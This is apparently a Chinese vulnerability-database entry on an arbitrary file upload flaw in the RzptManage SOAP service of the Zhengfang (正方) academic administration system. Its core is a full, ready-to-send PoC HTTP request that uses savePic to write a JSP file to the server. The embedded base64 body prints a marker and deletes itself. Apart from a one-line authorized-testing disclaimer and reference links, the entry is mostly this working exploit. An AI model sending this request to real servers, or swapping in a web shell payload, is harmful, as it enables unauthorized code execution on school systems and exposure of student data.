---
title: 正方教务管理系统 RzptManage 任意文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: ''
product: 正方教务管理系统
published: '2023-11-01'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/76ff5c9b-0253-490b-b40f-3495c6a5b6b7
biupoc_url: https://poc.biu.life/ti/URRWQnVxUFnG2ggpaEMYbTclhkULmc8uIvY--_DEmiy-RgL3JF4QUGAJpo6TZCKVAu6gsDqDlVAISbsARv78CMoxqaZNjPz_-nXkHy__LiWYNLF_FcZy
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%AD%A3%E6%96%B9/%E6%AD%A3%E6%96%B9%E6%95%B0%E5%AD%97%E5%8C%96%E6%A0%A1%E5%9B%AD%E5%B9%B3%E5%8F%B0RzptManage%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/hackoadmin/POC2
- https://github.com/eeeeeeeeee-code/POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/SecNN/SecNN-Wiki/blob/main/README.md
- https://github.com/zeroChen00/exp-poc
- https://github.com/laoa1573/wiki
- https://www.gm7.org/archives/41062
- https://www.sxcast.edu.cn/uploadfile/ueditor/file/202510/1761869308d5a4ea.pdf
---

# 正方教务管理系统 RzptManage 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/URRWQnVxUFnG2ggpaEMYbTclhkULmc8uIvY--_DEmiy-RgL3JF4QUGAJpo6TZCKVAu6gsDqDlVAISbsARv78CMoxqaZNjPz_-nXkHy__LiWYNLF_FcZy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：正方教务管理系统
- **收录日期**：2023-11-01
- **PoC 状态**：Public

## 描述

正方教务管理系统 RzptManage 任意文件上传漏洞

## PoC

```http
POST /zfca/axis/RzptManage HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 795
Content-Type: text/xml;charset=UTF-8
Sec-Ch-Ua: "Google Chrome";v="105", "Not)A;Brand";v="8", "Chromium";v="105"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Soapaction: 
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:pub="http://pubService.webServices.zfca.zfsoft.com">
   <soapenv:Header/>
   <soapenv:Body>
      <pub:savePic soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
         <filepath xsi:type="soapenc:string" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">tt1.jsp</filepath>
         <bytes xsi:type="soapenc:base64Binary" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">PCUgb3V0LnByaW50bG4oMTIzKTtuZXcgamF2YS5pby5GaWxlKGFwcGxpY2F0aW9uLmdldFJlYWxQYXRoKHJlcXVlc3QuZ2V0U2VydmxldFBhdGgoKSkpLmRlbGV0ZSgpOyU+</bytes>
      </pub:savePic>
   </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2023/2023_正方教务管理系统-rzptmanage-任意文件上传漏洞.http`](../../pocs/2023/2023_正方教务管理系统-rzptmanage-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/76ff5c9b-0253-490b-b40f-3495c6a5b6b7
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%AD%A3%E6%96%B9/%E6%AD%A3%E6%96%B9%E6%95%B0%E5%AD%97%E5%8C%96%E6%A0%A1%E5%9B%AD%E5%B9%B3%E5%8F%B0RzptManage%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/hackoadmin/POC2
- https://github.com/eeeeeeeeee-code/POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/SecNN/SecNN-Wiki/blob/main/README.md
- https://github.com/zeroChen00/exp-poc
- https://github.com/laoa1573/wiki
- https://www.gm7.org/archives/41062
- https://www.sxcast.edu.cn/uploadfile/ueditor/file/202510/1761869308d5a4ea.pdf
